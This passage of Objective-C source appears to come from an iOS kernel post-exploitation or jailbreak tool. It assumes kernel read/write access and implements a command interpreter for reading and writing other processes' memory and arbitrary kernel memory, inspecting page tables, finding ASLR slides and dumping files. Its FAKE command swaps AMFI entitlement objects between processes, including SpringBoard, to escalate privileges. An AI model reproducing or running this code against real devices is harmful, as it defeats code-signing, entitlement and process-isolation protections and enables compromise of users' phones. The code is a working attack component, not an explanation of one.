    uint64_t done = 0, okPages = 0, missPages = 0;
    while (done < size) {
        uint64_t cur = va + done;
        uint64_t page = cur & ~0x3fffULL;
        size_t off = (size_t)(cur & 0x3fffULL);
        size_t chunk = 0x4000 - off;
        if ((uint64_t)chunk > size - done) chunk = (size_t)(size - done);
        uint64_t pa = 0, leaf = 0;
        if (EPReconUserVAToPA(kernel, pmap, page, &pa, &leaf)) {
            uint64_t alias = EPPhysToVA(kernel, pa & ~0x3fffULL);
            if (alias && EPRead(kernel, alias + off, buf + done, chunk)) {
                okPages++;
                done += chunk;
                continue;
            }
        }
        missPages++;
        memset(buf + done, 0, chunk);
        done += chunk;
    }
    BOOL w = [data writeToFile:outPath atomically:YES];
    return [NSString stringWithFormat:
        @"R va=0x%llx size=0x%llx okPages=%llu missPages=%llu file=%@ write=%d",
        (unsigned long long)va, (unsigned long long)size,
        (unsigned long long)okPages, (unsigned long long)missPages,
        outPath.lastPathComponent, w];
}

static NSString *EPReconWriteMem(TCKernel *kernel, uint64_t pmap, uint64_t va,
                                 const uint8_t *src, size_t size) {
    uint64_t done = 0, okPages = 0, roBlocked = 0, walkFail = 0;
    while (done < size) {
        uint64_t cur = va + done;
        uint64_t page = cur & ~0x3fffULL;
        size_t off = (size_t)(cur & 0x3fffULL);
        size_t chunk = 0x4000 - off;
        if (chunk > size - done) chunk = size - done;
        uint64_t pa = 0, leaf = 0;
        if (!EPReconUserVAToPA(kernel, pmap, page, &pa, &leaf)) {
            walkFail++;
            break;
        }
        uint64_t alias = EPPhysToVA(kernel, pa & ~0x3fffULL);
        if (!alias) {
            walkFail++;
            break;
        }
        uint64_t apte = 0;
        if (!EPKernelLeafInfo(kernel, alias, &apte) || ((apte >> 7) & 1)) {
            roBlocked++;
            break;
        }
        if (![kernel writeBuffer:alias + off input:src + done size:chunk]) {
            walkFail++;
            break;
        }
        size_t vlen = chunk < 64 ? chunk : 64;
        uint8_t verify[64] = {0};
        if (EPRead(kernel, alias + off, verify, vlen) &&
            memcmp(verify, src + done, vlen) != 0) {
            return [NSString stringWithFormat:
                @"W va=0x%llx verifyMismatch at written=0x%llx",
                (unsigned long long)va, (unsigned long long)done];
        }
        okPages++;
        done += chunk;
    }
    return [NSString stringWithFormat:
        @"W va=0x%llx written=0x%llx/0x%zx okPages=%llu roBlocked=%llu walkFail=%llu",
        (unsigned long long)va, (unsigned long long)done, size,
        (unsigned long long)okPages, (unsigned long long)roBlocked,
        (unsigned long long)walkFail];
}

static NSString *EPReconMapList(TCKernel *kernel, uint64_t map, int maxEntries,
                                NSString *outPath) {
    uint64_t h0 = 0;
    if (!EPRead(kernel, map, &h0, 8)) return @"ERR M map header unreadable";
    uint64_t entry = EPNormalizePointer(h0);
    NSMutableString *s = [NSMutableString string];
    int n = 0;
    for (int i = 0; i < maxEntries && EPIsValidKernelVA(entry) && entry != map &&
         (entry & 7) == 0; ++i) {
        uint64_t raw[5] = {0};
        if (!EPRead(kernel, entry, raw, 0x28)) break;
        uint64_t nextRaw = raw[1], start = raw[2], end = raw[3];
        uint64_t flagsWord = 0;
        if (!EPRead(kernel, entry + 0x38, &flagsWord, 8)) break;
        uint32_t flags = (uint32_t)flagsWord;
        if (start >= end || end > 0x100000000000ULL) break;
        [s appendFormat:@"%d 0x%llx 0x%llx entry=0x%llx p=%u mp=%u f=0x%x\n",
            n, (unsigned long long)start, (unsigned long long)end,
            (unsigned long long)entry, (flags & 0x70) >> 4,
            (flags & 0xf00) >> 8, flags];
        n++;
        uint64_t next = EPNormalizePointer(nextRaw);
        if (!EPIsValidKernelVA(next) || next == entry || next == map ||
            (next & 7) != 0)
            break;
        entry = next;
    }
    [s writeToFile:outPath atomically:YES encoding:NSUTF8StringEncoding
              error:nil];
    return [NSString stringWithFormat:@"M entries=%d file=%@", n,
        outPath.lastPathComponent];
}

/* ---- AMFI OSEntitlements live-object experiments (recon) ---- */
typedef struct {
    uint64_t obj;
    uint64_t data;
    BOOL valid;
} EPAMFIEntInfo;

static BOOL EPResolveAMFIEnt(TCKernel *kernel, uint64_t proc,
                             EPAMFIEntInfo *info) {
    memset(info, 0, sizeof(*info));
    if (!proc) return NO;
    uint64_t procRO = 0, cred = 0, crRaw = 0, lab = 0, slot0 = 0, dataRaw = 0;
    if (!EPRead(kernel, proc + 0x18, &procRO, 8)) return NO;
    procRO = EPNormalizePointer(procRO);
    if (!EPIsKernelPointer(procRO) ||
        !EPRead(kernel, procRO + 0x30, &cred, 8)) return NO;
    cred = EPNormalizePointer(cred);
    if (!EPIsKernelPointer(cred) ||
        !EPRead(kernel, cred + 0x78, &crRaw, 8)) return NO;
    lab = EPNormalizePointer(crRaw);
    if (!EPIsKernelPointer(lab) ||
        !EPRead(kernel, lab + 8, &slot0, 8)) return NO;
    slot0 = EPNormalizePointer(slot0);
    if (!EPIsKernelPointer(slot0) ||
        !EPRead(kernel, slot0 + 0x10, &dataRaw, 8)) return NO;
    info->obj = slot0;
    info->data = EPNormalizePointer(dataRaw);
    info->valid = EPIsKernelPointer(info->data);
    return info->valid;
}

static uint8_t *gEPFakePage;
static EPAMFIEntInfo gEPFakeOrigSB;
static EPAMFIEntInfo gEPFakeOrigSelf;

static uint64_t EPFakeSelfAlias(TCKernel *kernel, uint8_t *buf,
                                uint64_t *paOut, uint64_t *leafOut) {
    TCProcessInfo *selfInfo = [TCProcess.shared processForPID:getpid()];
    if (!selfInfo.procAddress) return 0;
    BOOL fromRO = NO;
    uint64_t task = EPTaskForProc(kernel, selfInfo.procAddress, &fromRO);
    uint64_t map = task ? EPMapForTask(kernel, task) : 0;
    uint64_t pmapRaw = 0;
    if (!map || !EPRead(kernel, map + 0x58, &pmapRaw, 8)) return 0;
    uint64_t pmap = EPNormalizePointer(pmapRaw);
    if (!EPIsKernelPointer(pmap)) return 0;
    uint64_t va = (uint64_t)(uintptr_t)buf;
    uint64_t pa = 0, leaf = 0;
    if (!EPReconUserVAToPA(kernel, pmap, va & ~0x3fffULL, &pa, &leaf))
        return 0;
    uint64_t alias = EPPhysToVA(kernel, pa & ~0x3fffULL);
    if (paOut) *paOut = pa;
    if (leafOut) *leafOut = leaf;
    return alias ? alias + (va & 0x3fffULL) : 0;
}

NSString *TCReconRunBatch(TCKernel *kernel, NSString *cmdText, NSString *docsDir) {
    if (!kernel.ready) return @"ERR kernel not ready\n";
    NSMutableString *out = [NSMutableString string];
    NSArray<NSString *> *lines = [cmdText componentsSeparatedByCharactersInSet:
        [NSCharacterSet newlineCharacterSet]];
    for (NSString *rawLine in lines) {
        NSString *line = [rawLine stringByTrimmingCharactersInSet:
            [NSCharacterSet whitespaceAndNewlineCharacterSet]];
        if (!line.length || [line hasPrefix:@"#"]) continue;
        NSArray<NSString *> *parts = [line componentsSeparatedByCharactersInSet:
            [NSCharacterSet whitespaceCharacterSet]];
        NSMutableArray<NSString *> *tok = [NSMutableArray array];
        for (NSString *x in parts) if (x.length) [tok addObject:x];
        if (!tok.count) continue;
        NSString *op = tok[0].uppercaseString;
        if ([op isEqualToString:@"PING"]) {
            [out appendString:@"PONG\n"];
        } else if ([op isEqualToString:@"PROCS"] && tok.count >= 2) {
            NSString *name = tok[1].lastPathComponent;
            NSString *path = [docsDir stringByAppendingPathComponent:name];
            NSMutableString *s = [NSMutableString string];
            NSArray *all = [TCProcess.shared allProcesses];
            for (TCProcessInfo *pi in all) {
                [s appendFormat:@"%d %@ 0x%llx\n", pi.pid, pi.name ?: @"?",
                    (unsigned long long)pi.procAddress];
            }
            [s writeToFile:path atomically:YES encoding:NSUTF8StringEncoding
                      error:nil];
            [out appendFormat:@"PROCS n=%lu file=%@\n",
                (unsigned long)all.count, name];
        } else if ([op isEqualToString:@"R"] && tok.count >= 5) {
            TCProcessInfo *pi = EPReconFindProcess(tok[1]);
            uint64_t va = EPReconParseHex(tok[2]);
            uint64_t size = EPReconParseHex(tok[3]);
            NSString *name = tok[4].lastPathComponent;
            NSString *path = [docsDir stringByAppendingPathComponent:name];
            uint64_t map = 0, pmap = 0;
            if (!pi || !EPReconProcMap(kernel, pi, &map, &pmap)) {
                [out appendFormat:@"ERR R proc=%@ map unavailable\n", tok[1]];
            } else {
                [out appendFormat:@"%@\n", EPReconReadMem(kernel, pmap, va, size, path)];
            }
        } else if ([op isEqualToString:@"M"] && tok.count >= 3) {
            TCProcessInfo *pi = EPReconFindProcess(tok[1]);
            int maxEntries = (int)strtol(tok[2].UTF8String, NULL, 0);
            if (maxEntries <= 0 || maxEntries > 20000) maxEntries = 2000;
            NSString *name = tok[3].lastPathComponent;
            NSString *path = [docsDir stringByAppendingPathComponent:name];
            uint64_t map = 0, pmap = 0;
            if (!pi || !EPReconProcMap(kernel, pi, &map, &pmap)) {
                [out appendFormat:@"ERR M proc=%@ map unavailable\n", tok[1]];
            } else {
                [out appendFormat:@"%@\n", EPReconMapList(kernel, map, maxEntries, path)];
            }
        } else if ([op isEqualToString:@"W"] && tok.count >= 4) {
            TCProcessInfo *pi = EPReconFindProcess(tok[1]);
            uint64_t va = EPReconParseHex(tok[2]);
            NSString *hex = tok[3];
            if ([hex hasPrefix:@"0x"] || [hex hasPrefix:@"0X"])
                hex = [hex substringFromIndex:2];
            NSMutableData *bytes = [NSMutableData data];
            BOOL okHex = hex.length > 0 && (hex.length % 2) == 0 &&
                hex.length <= 8192;
            for (NSUInteger i = 0; okHex && i + 1 < hex.length; i += 2) {
                NSString *pair = [hex substringWithRange:NSMakeRange(i, 2)];
                unsigned int v = 0;
                if (![[NSScanner scannerWithString:pair] scanHexInt:&v]) {
                    okHex = NO;
                    break;
                }
                uint8_t b = (uint8_t)v;
                [bytes appendBytes:&b length:1];
            }
            uint64_t map = 0, pmap = 0;
            if (!okHex) {
                [out appendString:@"ERR W bad hex\n"];
            } else if (!pi || !EPReconProcMap(kernel, pi, &map, &pmap)) {
                [out appendFormat:@"ERR W proc=%@ map unavailable\n", tok[1]];
            } else {
                [out appendFormat:@"%@\n", EPReconWriteMem(kernel, pmap, va,
                    bytes.bytes, bytes.length)];
            }
        } else if ([op isEqualToString:@"WF"] && tok.count >= 4) {
            TCProcessInfo *pi = EPReconFindProcess(tok[1]);
            uint64_t va = EPReconParseHex(tok[2]);
            float f = strtof(tok[3].UTF8String, NULL);
            uint32_t bits = 0;
            memcpy(&bits, &f, 4);
            uint8_t b[4] = {0};
            memcpy(b, &bits, 4);
            uint64_t map = 0, pmap = 0;
            if (!pi || !EPReconProcMap(kernel, pi, &map, &pmap)) {
                [out appendFormat:@"ERR WF proc=%@ map unavailable\n", tok[1]];
            } else {
                [out appendFormat:@"WF val=%@ bits=0x%08x %@\n",
                    tok[3], bits, EPReconWriteMem(kernel, pmap, va, b, 4)];
            }
        } else if ([op isEqualToString:@"FR"] && tok.count >= 5) {
            NSString *path = tok[1];
            uint64_t foff = EPReconParseHex(tok[2]);
            uint64_t fsize = EPReconParseHex(tok[3]);
            NSString *name = tok[4].lastPathComponent;
            NSString *outPath = [docsDir stringByAppendingPathComponent:name];
            if (fsize == 0 || fsize > (96ULL << 20)) {
                [out appendString:@"ERR FR size out of range\n"];
            } else {
                NSFileHandle *fh = [NSFileHandle fileHandleForReadingAtPath:path];
                if (!fh) {
                    [out appendFormat:@"ERR FR open failed path=%@\n", path];
                } else {
                    @try {
                        [fh seekToFileOffset:(unsigned long long)foff];
                        NSData *d = [fh readDataOfLength:(NSUInteger)fsize];
                        BOOL w = d && [d writeToFile:outPath atomically:YES];
                        [out appendFormat:
                            @"FR path=%@ off=0x%llx size=0x%llx got=0x%lx write=%d file=%@\n",
                            path, (unsigned long long)foff,
                            (unsigned long long)fsize,
                            (unsigned long)(d.length), w, name];
                    } @catch (NSException *ex) {
                        [out appendFormat:@"ERR FR exception %@\n",
                            ex.reason ?: @"unknown"];
                    }
                    [fh closeFile];
                }
            }
        } else if ([op isEqualToString:@"FLS"] && tok.count >= 3) {
            NSString *path = tok[1];
            NSString *name = tok[2].lastPathComponent;
            NSString *outPath = [docsDir stringByAppendingPathComponent:name];
            NSError *le = nil;
            NSArray<NSString *> *ents = [[NSFileManager defaultManager]
                contentsOfDirectoryAtPath:path error:&le];
            NSMutableString *s = [NSMutableString string];
            for (NSString *e in ents) {
                NSString *full = [path stringByAppendingPathComponent:e];
                NSDictionary *attr = [[NSFileManager defaultManager]
                    attributesOfItemAtPath:full error:nil];
                unsigned long long sz =
                    [attr[NSFileSize] unsignedLongLongValue];
                [s appendFormat:@"%@ %llu\n", e, sz];
            }
            [s writeToFile:outPath atomically:YES
                   encoding:NSUTF8StringEncoding error:nil];
            [out appendFormat:@"FLS n=%lu file=%@ err=%@\n",
                (unsigned long)ents.count, name,
                le.localizedDescription ?: @"none"];
        } else if ([op isEqualToString:@"UH"] && tok.count >= 4) {
            TCProcessInfo *pi = EPReconFindProcess(tok[1]);
            uint64_t va = EPReconParseHex(tok[2]);
            uint64_t size = EPReconParseHex(tok[3]);
            if (size > 2048) size = 2048;
            uint64_t map = 0, pmap = 0;
            if (!pi || !EPReconProcMap(kernel, pi, &map, &pmap)) {
                [out appendFormat:@"ERR UH proc=%@ map unavailable\n", tok[1]];
            } else {
                uint8_t *buf = calloc(1, (size_t)size);
                if (!buf) {
                    [out appendString:@"ERR UH alloc\n"];
                } else {
                    BOOL ok = YES;
                    uint64_t done = 0;
                    while (done < size) {
                        uint64_t cur = va + done;
                        uint64_t page = cur & ~0x3fffULL;
                        size_t off = (size_t)(cur & 0x3fffULL);
                        size_t chunk = 0x4000 - off;
                        if ((uint64_t)chunk > size - done)
                            chunk = (size_t)(size - done);
                        uint64_t pa = 0, leaf = 0;
                        if (!EPReconUserVAToPA(kernel, pmap, page, &pa, &leaf)) {
                            ok = NO;
                            break;
                        }
                        uint64_t alias = EPPhysToVA(kernel, pa & ~0x3fffULL);
                        if (!alias || !EPRead(kernel, alias + off,
                                              buf + done, chunk)) {
                            ok = NO;
                            break;
                        }
                        done += chunk;
                    }
                    NSMutableString *hex = [NSMutableString string];
                    if (ok) {
                        for (uint64_t k = 0; k < size; ++k)
                            [hex appendFormat:@"%02x", buf[k]];
                    }
                    [out appendFormat:@"UH va=0x%llx size=0x%llx ok=%d data=%@\n",
                        (unsigned long long)va, (unsigned long long)size,
                        ok, ok ? hex : @"-"];
                    free(buf);
                }
            }
        } else if ([op isEqualToString:@"KH"] && tok.count >= 3) {
            uint64_t va = EPReconParseHex(tok[1]);
            uint64_t size = EPReconParseHex(tok[2]);
            if (size > 4096) size = 4096;
            uint8_t *buf = calloc(1, (size_t)size);
            if (!buf) {
                [out appendString:@"ERR KH alloc\n"];
            } else {
                BOOL ok = EPRead(kernel, va, buf, (size_t)size);
                NSMutableString *hex = [NSMutableString string];
                if (ok) {
                    for (uint64_t k = 0; k < size; ++k)
                        [hex appendFormat:@"%02x", buf[k]];
                }
                [out appendFormat:@"KH va=0x%llx size=0x%llx ok=%d data=%@\n",
                    (unsigned long long)va, (unsigned long long)size,
                    ok, ok ? hex : @"-"];
                free(buf);
            }
        } else if ([op isEqualToString:@"KPTE"] && tok.count >= 2) {
            uint64_t va = EPReconParseHex(tok[1]);
            uint64_t pte = 0;
            BOOL ok = EPKernelLeafInfo(kernel, va, &pte);
            [out appendFormat:@"KPTE va=0x%llx ok=%d pte=0x%llx ap2ro=%d\n",
                (unsigned long long)va, ok, (unsigned long long)pte,
                ok ? (int)((pte >> 7) & 1) : -1];
        } else if ([op isEqualToString:@"KR"] && tok.count >= 4) {
            uint64_t va = EPReconParseHex(tok[1]);
            uint64_t size = EPReconParseHex(tok[2]);
            NSString *name = tok[3].lastPathComponent;
            NSString *path = [docsDir stringByAppendingPathComponent:name];
            if (size == 0 || size > (64ULL << 20)) {
                [out appendString:@"ERR KR size out of range\n"];
            } else {
                NSMutableData *data = [NSMutableData dataWithLength:(NSUInteger)size];
                uint8_t *buf = data.mutableBytes;
                uint64_t done = 0;
                uint64_t chunks = 0;
                BOOL ok = YES;
                while (done < size) {
                    size_t chunk = 0x4000;
                    if ((uint64_t)chunk > size - done)
                        chunk = (size_t)(size - done);
                    if (!EPRead(kernel, va + done, buf + done, chunk)) {
                        ok = NO;
                        break;
                    }
                    done += chunk;
                    chunks++;
                }
                BOOL w = ok && [data writeToFile:path atomically:YES];
                [out appendFormat:@"KR va=0x%llx size=0x%llx ok=%d chunks=%llu write=%d file=%@\n",
                    (unsigned long long)va, (unsigned long long)size, ok,
                    (unsigned long long)chunks, w, name];
            }
        } else if ([op isEqualToString:@"KW"] && tok.count >= 3) {
            uint64_t va = EPReconParseHex(tok[1]);
            NSString *hex = tok[2];
            if ([hex hasPrefix:@"0x"] || [hex hasPrefix:@"0X"])
                hex = [hex substringFromIndex:2];
            NSMutableData *bytes = [NSMutableData data];
            BOOL okHex = hex.length > 0 && (hex.length % 2) == 0 &&
                hex.length <= 8192;
            for (NSUInteger i = 0; okHex && i + 1 < hex.length; i += 2) {
                unsigned int v = 0;
                NSString *pair = [hex substringWithRange:NSMakeRange(i, 2)];
                if (![[NSScanner scannerWithString:pair] scanHexInt:&v]) {
                    okHex = NO;
                    break;
                }
                uint8_t b = (uint8_t)v;
                [bytes appendBytes:&b length:1];
            }
            uint64_t pte = 0;
            BOOL pteOK = EPKernelLeafInfo(kernel, va, &pte);
            BOOL pteRO = pteOK && ((pte >> 7) & 1);
            if (!okHex) {
                [out appendString:@"ERR KW bad hex\n"];
            } else if (!pteOK) {
                [out appendString:@"ERR KW pte lookup failed\n"];
            } else if (pteRO) {
                [out appendFormat:@"ERR KW page read-only pte=0x%llx\n",
                    (unsigned long long)pte];
            } else {
                BOOL w = [kernel writeBuffer:va input:bytes.bytes
                                        size:bytes.length];
                uint8_t verify[32] = {0};
                size_t vlen = bytes.length < sizeof(verify) ?
                    bytes.length : sizeof(verify);
                BOOL r = EPRead(kernel, va, verify, vlen);
                BOOL match = r && memcmp(verify, bytes.bytes, vlen) == 0;
                [out appendFormat:@"KW va=0x%llx len=0x%lx wrote=%d read=%d match=%d\n",
                    (unsigned long long)va, (unsigned long)bytes.length,
                    w, r, match];
            }
        } else if ([op isEqualToString:@"BASE"] && tok.count >= 2) {
            TCProcessInfo *pi = EPReconFindProcess(tok[1]);
            uint64_t map = 0, pmap = 0;
            if (!pi || !EPReconProcMap(kernel, pi, &map, &pmap)) {
                [out appendFormat:@"ERR BASE proc=%@ unavailable\n", tok[1]];
            } else {
                uint64_t h0 = 0;
                (void)EPRead(kernel, map, &h0, 8);
                uint64_t entry = EPNormalizePointer(h0);
                BOOL found = NO;
                for (int i = 0; i < 300 && EPIsValidKernelVA(entry) &&
                     entry != map && (entry & 7) == 0; ++i) {
                    uint64_t raw[5] = {0};
                    if (!EPRead(kernel, entry, raw, 0x28)) break;
                    uint64_t nextRaw = raw[1], start = raw[2], end = raw[3];
                    uint64_t flagsWord = 0;
                    if (!EPRead(kernel, entry + 0x38, &flagsWord, 8)) break;
                    uint32_t prot = ((uint32_t)flagsWord & 0x70) >> 4;
                    if (start >= end || end > 0x100000000000ULL) break;
                    if (prot & 4) {
                        uint8_t m[4] = {0};
                        uint64_t page = start & ~0x3fffULL;
                        uint64_t pa = 0, leaf = 0;
                        if (EPReconUserVAToPA(kernel, pmap, page, &pa, &leaf)) {
                            uint64_t alias = EPPhysToVA(kernel, pa & ~0x3fffULL);
                            if (alias && EPRead(kernel, alias + (start & 0x3fffULL),
                                                m, 4)) {
                                uint32_t magic = 0;
                                memcpy(&magic, m, 4);
                                if (magic == 0xfeedfacf) {
                                    uint64_t slide = start - 0x100000000ULL;
                                    [out appendFormat:@"BASE %@ pid=%d base=0x%llx slide=0x%llx\n",
                                        pi.name ?: @"?", pi.pid,
                                        (unsigned long long)start,
                                        (unsigned long long)slide];
                                    found = YES;
                                    break;
                                }
                            }
                        }
                    }
                    uint64_t next = EPNormalizePointer(nextRaw);
                    if (!EPIsValidKernelVA(next) || next == entry ||
                        next == map || (next & 7) != 0)
                        break;
                    entry = next;
                }
                if (!found)
                    [out appendFormat:@"ERR BASE %@ Mach-O not found\n", tok[1]];
            }
        } else if ([op isEqualToString:@"TXMALLOW"] && tok.count >= 2) {
            TCProcessInfo *pi = EPReconFindProcess(tok[1]);
            uint64_t allows = 0;
            BOOL ok = pi.procAddress &&
                EPReadProcTXMAllows(kernel, pi.procAddress, &allows);
            [out appendFormat:@"TXMALLOW %@ ok=%d allows=0x%llx bit0=%llu\n",
                tok[1], ok, (unsigned long long)allows,
                (unsigned long long)(allows & 1)];
        } else if ([op isEqualToString:@"ENT"] && tok.count >= 2) {
            TCProcessInfo *pi = EPReconFindProcess(tok[1]);
            EPAMFIEntInfo info;
            if (!pi || !EPResolveAMFIEnt(kernel, pi.procAddress, &info)) {
                [out appendFormat:@"ENT %@ ERR resolve\n", tok[1]];
            } else {
                uint8_t ebuf[0xf0];
                memset(ebuf, 0, sizeof(ebuf));
                BOOL rok = EPRead(kernel, info.data, ebuf, sizeof(ebuf));
                NSMutableString *hex = [NSMutableString string];
                if (rok) for (size_t k = 0; k < sizeof(ebuf); ++k)
                    [hex appendFormat:@"%02x", ebuf[k]];
                [out appendFormat:@"ENT %@ obj=0x%llx data=0x%llx rok=%d hex=%@\n",
                    tok[1], (unsigned long long)info.obj,
                    (unsigned long long)info.data, rok,
                    rok ? hex : @"-"];
            }
        } else if ([op isEqualToString:@"FAKE"] && tok.count >= 3) {
            TCProcessInfo *ti = EPReconFindProcess(tok[1]);
            TCProcessInfo *si = EPReconFindProcess(tok[2]);
            EPAMFIEntInfo tinfo, sinfo;
            if (!ti || !si ||
                !EPResolveAMFIEnt(kernel, ti.procAddress, &tinfo) ||
                !EPResolveAMFIEnt(kernel, si.procAddress, &sinfo)) {
                [out appendFormat:@"FAKE %@<-%@ ERR resolve\n", tok[1], tok[2]];
            } else {
                if (!gEPFakePage) {
                    void *p = NULL;
                    if (posix_memalign(&p, 0x4000, 0x4000) == 0 && p) {
                        memset(p, 0, 0x4000);
                        gEPFakePage = (uint8_t *)p;
                    }
                }
                if (!gEPFakePage) {
                    [out appendFormat:@"FAKE %@<-%@ ERR page alloc\n",
                        tok[1], tok[2]];
                } else {
                    memset(gEPFakePage, 0, 0x4000);
                    BOOL cp = EPRead(kernel, sinfo.data, gEPFakePage, 0xf0);
                    if (cp) memcpy(gEPFakePage, &tinfo.obj, 8);
                    uint64_t pa = 0, leaf = 0;
                    uint64_t alias = cp ? EPFakeSelfAlias(kernel, gEPFakePage,
                                                          &pa, &leaf) : 0;
                    uint64_t vback = 0;
                    BOOL vok = alias && EPRead(kernel, alias, &vback, 8);
                    BOOL wrote = NO, backOK = NO;
                    uint64_t back = 0;
                    if (alias && vok && vback == tinfo.obj) {
                        wrote = [kernel writeBuffer:tinfo.obj + 0x10
                                               input:&alias size:8];
                        backOK = EPRead(kernel, tinfo.obj + 0x10, &back, 8);
                    }
                    if (strcmp(tok[1].UTF8String, "SpringBoard") == 0)
                        gEPFakeOrigSB = tinfo;
                    else if (strcmp(tok[1].UTF8String, "Hvrizxn") == 0)
                        gEPFakeOrigSelf = tinfo;
                    [out appendFormat:
                        @"FAKE %@<-%@ obj=0x%llx old=0x%llx src=0x%llx "
                        @"page=0x%llx pa=0x%llx leaf=0x%llx alias=0x%llx "
                        @"cp=%d vok=%d vback=0x%llx wrote=%d backOK=%d back=0x%llx\n",
                        tok[1], tok[2], (unsigned long long)tinfo.obj,
                        (unsigned long long)tinfo.data,
                        (unsigned long long)sinfo.data,
                        (unsigned long long)(uintptr_t)gEPFakePage,
                        (unsigned long long)pa, (unsigned long long)leaf,
                        (unsigned long long)alias, cp, vok,
                        (unsigned long long)vback, wrote, backOK,
                        (unsigned long long)back];
                }
            }
        } else if ([op isEqualToString:@"FAKERESTORE"] && tok.count >= 2) {
            EPAMFIEntInfo orig;
            memset(&orig, 0, sizeof(orig));
            if (strcmp(tok[1].UTF8String, "SpringBoard") == 0)
                orig = gEPFakeOrigSB;
            else if (strcmp(tok[1].UTF8String, "Hvrizxn") == 0)
                orig = gEPFakeOrigSelf;
            if (!orig.valid) {
                [out appendFormat:@"FAKERESTORE %@ ERR no saved orig\n", tok[1]];
            } else {
                BOOL w = [kernel writeBuffer:orig.obj + 0x10
                                        input:&orig.data size:8];
                uint64_t back = 0;
                BOOL r = EPRead(kernel, orig.obj + 0x10, &back, 8);
                [out appendFormat:
                    @"FAKERESTORE %@ obj=0x%llx data=0x%llx wrote=%d backOK=%d back=0x%llx\n",
                    tok[1], (unsigned long long)orig.obj,
                    (unsigned long long)orig.data, w, r,
                    (unsigned long long)back];
            }
        } else if ([op isEqualToString:@"PTRACEME"] ||
                   ([op isEqualToString:@"PTRACETRY"] && tok.count >= 2)) {
            BOOL isAttach = [op isEqualToString:@"PTRACETRY"];
            pid_t pid = isAttach ?
                (pid_t)strtol(tok[1].UTF8String, NULL, 0) : 0;
            EPMsgbuf mbPre = EPMsgbufSnapshot(kernel);
            errno = 0;
            long ret = isAttach ? syscall(26, 14, pid, 0, 0)
                                : syscall(26, 0, 0, 0, 0);
            int e = errno;
            EPLogMsgbufDelta(kernel, mbPre,
                isAttach ? @"PTRACETRY" : @"PTRACEME");
            uint32_t lf = 0;
            uint64_t allows = 0;
            BOOL aok = NO;
            if (isAttach) {
                TCProcessInfo *t = [TCProcess.shared processForPID:pid];
                if (t.procAddress) {
                    lf = [kernel read32OrZero:t.procAddress + 0x448];
                    aok = EPReadProcTXMAllows(kernel, t.procAddress, &allows);
                }
            }
            if (isAttach && ret == 0) {
                errno = 0;
                long dret = syscall(26, 11, pid, 1, 0);
                int de = errno;
                [out appendFormat:@"PTRACETRY DETACH ret=%ld errno=%d\n",
                    dret, de];
            }
            [out appendFormat:
                @"%@ pid=%d ret=%ld errno=%d lflag=0x%x allowsOK=%d allows=0x%llx bit0=%llu\n",
                op, (int)pid, ret, e, lf, aok,
                (unsigned long long)allows,
                (unsigned long long)(allows & 1)];
        } else {
            [out appendFormat:@"ERR unknown/malformed: %@\n", line];
        }
    }
    return out;
}

static uint64_t EPBypassCredLabel(TCKernel *kernel, uint64_t proc) {
    uint64_t procRO = 0, cred = 0, crRaw = 0;
    if (!proc || !EPRead(kernel, proc + 0x18, &procRO, 8)) return 0;
    procRO = EPNormalizePointer(procRO);
    if (!EPIsKernelPointer(procRO) ||
        !EPRead(kernel, procRO + 0x30, &cred, 8)) return 0;
    cred = EPNormalizePointer(cred);
    if (!EPIsKernelPointer(cred) ||
        !EPRead(kernel, cred + 0x78, &crRaw, 8)) return 0;
    uint64_t lab = EPNormalizePointer(crRaw);
    return EPIsKernelPointer(lab) ? lab : 0;
}

__attribute__((unused)) static uint32_t EPReadBE32(const uint8_t *p) {
    return ((uint32_t)p[0] << 24) | ((uint32_t)p[1] << 16) |
           ((uint32_t)p[2] << 8) | (uint32_t)p[3];
}

/* Read the embedded SuperBlob's first CodeDirectory flags, the CMS slot
 * (type 0x10000) magic/length, and the LC_CODE_SIGNATURE range straight out
 * of the Mach-O file. */
__attribute__((unused)) static void EPInspectMachOSig(NSString *path, uint32_t *flagsOut,
                              uint32_t *cmsLenOut, uint32_t *cmsMagicOut,
                              uint32_t *sigOffOut, uint32_t *sigSizeOut) {
    uint32_t flags = 0xffffffffu, cmsLen = 0, cmsMagic = 0;
    uint32_t sigOff = 0, sigSize = 0;
    int fd = open(path.fileSystemRepresentation, O_RDONLY);
    if (fd >= 0) {
        off_t sz = lseek(fd, 0, SEEK_END);
        if (sz > 32 && sz < 16 * 1024 * 1024) {
            uint8_t *buf = (uint8_t *)malloc((size_t)sz);
            if (buf && pread(fd, buf, (size_t)sz, 0) == (ssize_t)sz) {
                const struct mach_header_64 *mh =
                    (const struct mach_header_64 *)buf;
                if (mh->magic == MH_MAGIC_64) {
                    uint32_t off = sizeof(*mh);
                    for (uint32_t i = 0; i < mh->ncmds &&
                         (off_t)off + 8 <= sz; ++i) {
                        const struct load_command *lc =
                            (const struct load_command *)(buf + off);
                        if (lc->cmdsize < 8 ||
                            (off_t)off + lc->cmdsize > sz) break;
                        if (lc->cmd == LC_CODE_SIGNATURE &&
                            lc->cmdsize >= sizeof(struct linkedit_data_command)) {
                            const struct linkedit_data_command *cs =
                                (const struct linkedit_data_command *)lc;
                            sigOff = cs->dataoff;
                            sigSize = cs->datasize;
                            if ((off_t)cs->dataoff + 12 <= sz) {
                                const uint8_t *sb = buf + cs->dataoff;
                                uint32_t count = EPReadBE32(sb + 8);
                                for (uint32_t k = 0; k < count &&
                                     (off_t)cs->dataoff + 12 +
                                     (off_t)(k + 1) * 8 <= sz; ++k) {
                                    uint32_t typ = EPReadBE32(sb + 12 + k * 8);
                                    uint32_t boff = EPReadBE32(sb + 16 + k * 8);
                                    if ((off_t)cs->dataoff + boff + 8 > sz)
                                        continue;
                                    uint32_t bm = EPReadBE32(sb + boff);
                                    uint32_t bl = EPReadBE32(sb + boff + 4);
                                    BOOL isCD = (typ == 0 ||
                                        (typ >= 0x1000 && typ <= 0x1004));
                                    if (isCD && bm == 0xfade0c02 &&
                                        (off_t)cs->dataoff + boff + 16 <= sz) {
                                        if (flags == 0xffffffffu)
                                            flags = EPReadBE32(sb + boff + 12);
                                    }
                                    if (typ == 0x10000) {
                                        cmsMagic = bm;
                                        cmsLen = bl;
                                    }
                                }
                            }
                        }
                        off += lc->cmdsize;
                    }
                }
            }
            if (buf) free(buf);
        }
        close(fd);
    }
    if (flagsOut) *flagsOut = flags;
    if (cmsLenOut) *cmsLenOut = cmsLen;
    if (cmsMagicOut) *cmsMagicOut = cmsMagic;
    if (sigOffOut) *sigOffOut = sigOff;
    if (sigSizeOut) *sigSizeOut = sigSize;
}

/* Read the msgbuf delta since pre as a printable string (no logging). */
